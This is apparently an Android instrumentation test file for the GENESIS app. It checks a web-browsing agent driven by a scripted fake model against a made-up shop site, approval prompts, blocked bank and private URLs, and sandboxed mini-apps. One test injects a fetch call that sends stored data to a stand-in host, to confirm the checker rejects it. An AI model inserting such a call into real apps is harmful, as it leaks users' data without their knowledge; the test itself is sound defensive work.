package com.genesis.app

import android.app.Activity
import android.app.UiAutomation
import android.content.Intent
import android.os.ParcelFileDescriptor
import androidx.test.ext.junit.runners.AndroidJUnit4
import androidx.test.platform.app.InstrumentationRegistry
import com.genesis.app.agent.BigEvents
import com.genesis.app.agent.ChatItem
import com.genesis.app.agent.Library
import com.genesis.app.agent.MadeItem
import com.genesis.app.agent.MiniApp
import com.genesis.app.agent.SavedReport
import com.genesis.app.miniapp.MiniAppActivity
import com.genesis.app.miniapp.MiniAppCheck
import com.genesis.app.service.WorkService
import com.genesis.app.ui.MainActivity
import com.genesis.app.web.WebSession
import com.genesis.extensions.MiniApps
import com.genesis.extensions.ModelTurn
import com.genesis.extensions.Msg
import com.genesis.extensions.ToolCall
import com.genesis.extensions.ToolChatModel
import com.genesis.extensions.ToolSpec
import com.genesis.extensions.WebResult
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.delay
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withContext
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith

/** The web operator and the small apps on a real Android WebView, with a made-up website and no AI key. */
@RunWith(AndroidJUnit4::class)
class WebAndAppsOnDeviceTest {
    private val inst = InstrumentationRegistry.getInstrumentation()
    private val context = inst.targetContext.applicationContext
    // Asked for with this flag so GENESIS's own accessibility service (the other tests) stays on.
    private val ua = inst.getUiAutomation(UiAutomation.FLAG_DONT_SUPPRESS_ACCESSIBILITY_SERVICES)
    private var screen: Activity? = null

    private val home = """<!DOCTYPE html><html lang="ar" dir="rtl"><head><meta name="viewport" content="width=device-width"><title>متجر النيل</title></head>
        <body style="font-family:sans-serif;padding:16px"><h1>متجر النيل</h1>
        <form action="https://shop.example.com/search" method="get"><input name="q" placeholder="ابحث عن منتج"><button>بحث</button></form>
        <form action="https://shop.example.com/contact" method="post"><textarea name="m" placeholder="رسالتك للمتجر"></textarea><button>إرسال الرسالة</button></form>
        <p><a href="https://bank.example.com/">ادفع عبر البنك</a></p></body></html>"""
    private val results = """<!DOCTYPE html><html lang="ar" dir="rtl"><head><meta name="viewport" content="width=device-width"><title>نتائج البحث</title></head>
        <body style="font-family:sans-serif;padding:16px"><h1>نتائج البحث</h1><p>سماعة بلوتوث: السعر 250 جنيه</p></body></html>"""
    private val sent = "<!DOCTYPE html><html><head><title>شكراً</title></head><body><h1>وصلت رسالتك</h1></body></html>"
    private val asked = java.util.Collections.synchronizedList(mutableListOf<String>())

    @Before fun site() {
        WebSession.testSite = { url -> asked += url; if ("/search" in url) results else if ("/contact" in url) sent else if ("shop.example.com" in url) home else "" }
        ua.executeShellCommand("pm grant com.genesis.app android.permission.POST_NOTIFICATIONS").close()
    }

    @After fun clean() {
        WebSession.testSite = null
        screen?.let { a -> inst.runOnMainSync { a.finish() } }
        Library.apps(context).forEach { Library.deleteApp(context, it) }
        Library.reports(context).forEach { Library.deleteReport(context, it.id) }
    }

    private fun shot(name: String) {
        inst.waitForIdleSync()
        Thread.sleep(700)
        ParcelFileDescriptor.AutoCloseInputStream(ua.executeShellCommand("screencap -p /sdcard/Download/genesis-$name.png")).use { it.readBytes() }
        // The same picture, small, in the test log.
        val full = ua.takeScreenshot() ?: return
        val small = android.graphics.Bitmap.createScaledBitmap(full.copy(android.graphics.Bitmap.Config.ARGB_8888, false), 400, 400 * full.height / full.width, true)
        val out = java.io.ByteArrayOutputStream()
        small.compress(android.graphics.Bitmap.CompressFormat.JPEG, 55, out)
        android.util.Base64.encodeToString(out.toByteArray(), android.util.Base64.NO_WRAP).chunked(2_800).forEachIndexed { i, part ->
            android.util.Log.i("GenesisE2E", "IMG $name $i $part")
        }
    }

    /** Compose screens do not answer Android's own search by text, so the tree is walked here. */
    private fun find(words: String, n: android.view.accessibility.AccessibilityNodeInfo? = ua.rootInActiveWindow): android.view.accessibility.AccessibilityNodeInfo? {
        if (n == null) return null
        if (n.isVisibleToUser && (n.text?.contains(words) == true || n.contentDescription?.contains(words) == true)) return n
        for (i in 0 until n.childCount) find(words, n.getChild(i))?.let { return it }
        return null
    }

    private fun openChat() { screen = inst.startActivitySync(Intent(context, MainActivity::class.java).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) }

    /** Plays the AI: each step looks at what the page shows, as a real model does. */
    private class Player(private vararg val steps: (String) -> ToolCall) : ToolChatModel {
        override val label = "test"
        val seen = mutableListOf<String>()
        override suspend fun turn(system: String, history: List<Msg>, tools: List<ToolSpec>, maxTokens: Int): ModelTurn {
            val page = (history.last() as Msg.User).text
            seen += page
            return ModelTurn("", listOf(steps[seen.size - 1](page)))
        }
    }

    private fun call(name: String, vararg args: Pair<String, Any>) = ToolCall("c", name, JsonObject(args.associate { (k, v) ->
        k to when (v) { is Int -> JsonPrimitive(v); is Boolean -> JsonPrimitive(v); else -> JsonPrimitive(v.toString()) } }))

    /** The number of the first element whose line has [words]. */
    private fun id(page: String, words: String): Int = Regex("\\[(\\d+)][^\\n]*" + Regex.escape(words)).find(page)?.groupValues?.get(1)?.toInt()
        ?: throw AssertionError("«$words» is not numbered in:\n$page")

    private fun browse(model: ToolChatModel, answer: Boolean, onAsk: () -> Unit = {}): Pair<WebResult, List<String>> = runBlocking {
        val questions = mutableListOf<String>()
        val item = ChatItem(1, fromUser = false, text = "")
        val run = async(Dispatchers.Default) {
            WorkService.during(context, "أتصفح الإنترنت من أجلك") {
                WebSession.run(context, model, "المطلوب", "https://shop.example.com/", BigEvents("web", item, { false }, {}), scheduled = false)
            }
        }
        while (!run.isCompleted) {
            delay(200)
            val q = withContext(Dispatchers.Main) { WebSession.ask } ?: continue
            questions += q.text
            onAsk()
            withContext(Dispatchers.Main) { q.answer.complete(answer) }
            delay(400)
        }
        run.await() to questions
    }

    @Test fun searchesASiteAndReadsTheAnswerWhileTheOwnerWatches() {
        openChat()
        val model = Player(
            { p -> call("type_text", "id" to id(p, "ابحث عن منتج"), "text" to "سماعة", "submit" to true, "risk" to "none") },
            { p -> assertTrue(p, "250" in p); shot("browser"); call("finish", "success" to true, "summary" to "السعر 250 جنيه", "evidence" to "السعر 250 جنيه") })
        val (r, questions) = browse(model, true)
        assertTrue(r.summary + model.seen, r.success && r.verified)
        assertTrue("a search needs no yes: $questions", questions.isEmpty())
        assertTrue(asked.toString(), asked.any { "/search?q=" in it })
        inst.waitForIdleSync()
        assertNull("the browser is freed after the job", WebSession.view)
    }

    @Test fun aMessageWaitsForYesAndBanksStayClosed() {
        openChat()
        fun script() = Player(
            { p -> call("type_text", "id" to id(p, "رسالتك للمتجر"), "text" to "هل عندكم توصيل؟") },
            { p -> call("click", "id" to id(p, "إرسال الرسالة"), "risk" to "none") },
            { _ -> call("finish", "success" to false, "summary" to "انتهى", "evidence" to "") })
        val (_, no) = browse(script(), false) { shot("approval") }
        assertEquals(1, no.size)
        assertTrue(no.single(), "هل عندكم توصيل؟" in no.single())
        assertTrue(asked.toString(), asked.none { "/contact" in it })
        browse(script(), true)
        assertTrue(asked.toString(), asked.any { "/contact" in it })
        assertNotNull(WebSession.refusal("https://bank.example.com/"))
        assertNotNull(WebSession.refusal("http://shop.example.com/"))
        assertNotNull(WebSession.refusal("https://192.168.0.1/"))
        assertNull(WebSession.refusal("https://shop.example.com/"))
    }

    @Test fun worksWithNoScreenForAScheduledTask() {
        val model = Player(
            { p -> call("type_text", "id" to id(p, "ابحث عن منتج"), "text" to "سماعة", "risk" to "none") },
            { p -> call("click", "id" to Regex("\\[(\\d+)]<button[^\\n]*بحث").find(p)!!.groupValues[1].toInt(), "risk" to "none") },
            { _ -> call("finish", "success" to true, "summary" to "ok", "evidence" to "250") })
        val (r, _) = browse(model, true)
        assertTrue(r.summary + model.seen, r.success && r.verified)
    }

    private val good = MiniApps.guard("""<!DOCTYPE html><html lang="ar" dir="rtl"><head><meta name="viewport" content="width=device-width,initial-scale=1"><style>
        body{background:#141311;color:#F4F1EC;font-family:system-ui;padding:16px}.c{background:#1B1A18;border:1px solid #34312D;border-radius:18px;padding:16px;margin:0 0 12px}
        b{color:#5EDBA6;font-size:28px}button{background:#5EDBA6;color:#10241C;border:0;border-radius:14px;padding:14px 20px;font-size:16px}</style></head>
        <body><div class="c">مجموع الديون<br><b id="n"></b></div><button onclick="add()">أضف 50</button>
        <script>let n=Number(localStorage.getItem('n')||0);function show(){document.getElementById('n').textContent=n+' جنيه'}function add(){n+=50;localStorage.setItem('n',n);show()}show()</script></body></html>""")

    @Test fun aSmallAppIsTestedKeepsItsDataAndHasNoInternet() = runBlocking {
        assertEquals(emptyList<String>(), MiniAppCheck.errors(context, good))
        val broken = MiniAppCheck.errors(context, good.replace("function show()", "function shaw()"))
        assertTrue(broken.toString(), broken.any { "show" in it })
        val leak = MiniAppCheck.errors(context, good.replace("show()</script>", "show();fetch('https://example.com/?d='+n)</script>"))
        assertTrue("sending data out must fail: $leak", leak.any { "example.com" in it || "Content Security" in it || "fetch" in it })
        assertTrue(MiniAppCheck.errors(context, MiniApps.guard("<!DOCTYPE html><html><head></head><body></body></html>")).any { "nothing" in it })

        val app = MiniApp(Library.newId("a"), "ديون العملاء", "💰", System.currentTimeMillis(), good, "يسجل ديون العملاء ويجمعها")
        assertTrue(Library.save(context, app))
        fun open() = inst.startActivitySync(MiniAppActivity.intent(context, app.id).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        fun web(a: Activity): android.webkit.WebView {
            fun find(v: android.view.View): android.webkit.WebView? = v as? android.webkit.WebView
                ?: (v as? android.view.ViewGroup)?.let { g -> (0 until g.childCount).firstNotNullOfOrNull { find(g.getChildAt(it)) } }
            repeat(50) { var w: android.webkit.WebView? = null; inst.runOnMainSync { w = find(a.window.decorView) }; w?.let { return it }; Thread.sleep(100) }
            throw AssertionError("no page on screen")
        }
        fun js(w: android.webkit.WebView, code: String): String {
            val latch = java.util.concurrent.CountDownLatch(1); var out = ""
            inst.runOnMainSync { w.evaluateJavascript(code) { out = it; latch.countDown() } }
            latch.await(10, java.util.concurrent.TimeUnit.SECONDS)
            return out
        }
        fun waitForJs(w: android.webkit.WebView, expr: String, expected: String) {
            repeat(50) {
                if (js(w, expr) == expected) return
                Thread.sleep(100)
            }
            assertEquals(expected, js(w, expr))
        }
        val first = open()
        val firstWeb = web(first)
        waitForJs(firstWeb, "typeof add", "\"function\"")
        assertEquals("\"100 جنيه\"", js(firstWeb, "add();add();document.getElementById('n').textContent"))
        assertEquals("\"100\"", js(firstWeb, "localStorage.getItem('n')"))
        shot("miniapp")
        inst.runOnMainSync { first.finish() }
        Thread.sleep(1_000)
        val again = open()
        val againWeb = web(again)
        waitForJs(againWeb, "typeof show", "\"function\"")
        assertEquals("\"100 جنيه\"", js(againWeb, "document.getElementById('n').textContent"))
        inst.runOnMainSync { again.finish() }
    }

    @Test fun theLibraryAndTheReportOpen() {
        val app = MiniApp(Library.newId("a"), "المصاريف", "🧾", System.currentTimeMillis(), good, "مصاريف البيت بالشهر", previous = good)
        Library.save(context, app)
        val report = SavedReport(Library.newId("r"), "أفضل ألواح الطاقة الشمسية للمنزل", System.currentTimeMillis(),
            "# أفضل ألواح الطاقة الشمسية للمنزل\n## الخلاصة\n- الأوفر سعراً هو النوع أ [1]\n\n| النوع | السعر |\n|---|---|\n| أ | 120 دولار |\n| ب | 150 دولار |\n\n## المصادر\n1. [موقع](https://example.com/a)", 1)
        Library.save(context, report)
        assertEquals(report, Library.report(context, report.id))
        val agent = com.genesis.app.agent.Agent.get(context)
        inst.runOnMainSync {
            agent.newChat()
            agent.items += ChatItem(9001, fromUser = false, text = "التقرير والتطبيق جاهزان", status = com.genesis.app.agent.Status.DONE).apply {
                made += MadeItem(MadeItem.REPORT, report.id, report.title); made += MadeItem(MadeItem.APP, app.id, app.name, app.icon)
            }
        }
        com.genesis.app.ui.Prefs.markSetupDone(context) // a new phone opens on the setup steps, not the chat
        openChat()
        shot("cards")
        fun tap(text: String) {
            repeat(30) {
                var n = find(text)
                while (n != null && !n.isClickable) n = n.parent
                if (n != null && n.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK)) { inst.waitForIdleSync(); return }
                Thread.sleep(200)
            }
            throw AssertionError("«$text» is not on the screen")
        }
        assertNotNull("the settings button fits on a narrow phone", find("الإعدادات"))
        tap("اقرأ التقرير كاملاً")
        shot("report")
        tap("رجوع")
        tap("الدردشات")
        tap("مكتبتي")
        shot("library")
        assertTrue(find("المصاريف") != null)
        // The cards come back with the saved chat.
        com.genesis.app.agent.ChatHistory.save(context, agent.items)
        assertEquals(2, com.genesis.app.agent.ChatHistory.load(context).last().made.size)
        inst.runOnMainSync { agent.newChat() }
    }
}
